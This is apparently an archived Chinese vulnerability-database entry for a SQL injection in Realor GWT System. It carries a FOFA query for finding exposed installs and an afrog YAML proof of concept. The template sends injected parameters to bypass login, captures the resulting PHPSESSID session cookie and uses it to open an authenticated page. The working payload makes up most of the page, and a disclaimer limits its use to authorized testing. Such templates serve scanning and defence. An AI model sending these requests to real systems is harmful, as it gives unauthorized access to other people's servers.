---
title: 'realor-gwt-system-sql-injection: Realor GWT System SQL injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Realor GWT System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/realor-gwt-system-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/ypPnwtReo_Rb6dtcXjgYrec2B6yTgQjBFLJqRHNeqhH-QlVh-wCz_MBxziw2jK3IOVzKj3QhPRwj3gbXBmDiIagzKfnUW4n9PKhT
references:
- https://github.com/mastersir-lab/realor-gwt-system-sql-injection
---

# realor-gwt-system-sql-injection: Realor GWT System SQL injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ypPnwtReo_Rb6dtcXjgYrec2B6yTgQjBFLJqRHNeqhH-QlVh-wCz_MBxziw2jK3IOVzKj3QhPRwj3gbXBmDiIagzKfnUW4n9PKhT) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Realor GWT System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="REALOR-天翼应用虚拟化系统"

## PoC

```yaml
id: realor-gwt-system-sql-injection

info:
  name: Realor GWT System SQL injection
  author: xpoc
  severity: high
  verified: true
  description: |-
    fofa: app="REALOR-天翼应用虚拟化系统"
  tags: realor,sqli
  created: 2023/06/23

rules:
  r0:
    request:
      method: GET
      path: /ConsoleExternalUploadApi.XGI?key=FarmName&initParams=command_uploadAuthorizeKeyFile__user_admin%27-%27__pwd_password123__serverIdStr_1&sign=7627a11bf8f214451e7929f05299b9f6
    expression: response.body.bcontains(b"未查询到符合条件的用户")
  r1:
    request:
      method: GET
      path: /AgentBoard.XGI?user='||'1&cmd=UserLogin
    expression: response.body.bcontains(b"CustomInfo") && response.headers["set-cookie"].contains("PHPSESSID")
    output:
      search: '"PHPSESSID=(?P<PHPSESSID>.*?);".bsubmatch(response.raw_header)'
      PHPSESSID: search["PHPSESSID"]
  r2:
    request:
      method: GET
      path: /Board.XGI
      headers:
        Cookie: PHPSESSID={{PHPSESSID}}
    expression: response.body.bcontains(b"src=\"custom/")
expression: r0() || r1() && r2()
```

独立文件：[`pocs/2025/2025_realor-gwt-system-sql-injection-realor-gwt-system-sql-injection.yaml`](../../pocs/2025/2025_realor-gwt-system-sql-injection-realor-gwt-system-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/realor-gwt-system-sql-injection.yaml
- https://github.com/mastersir-lab/realor-gwt-system-sql-injection
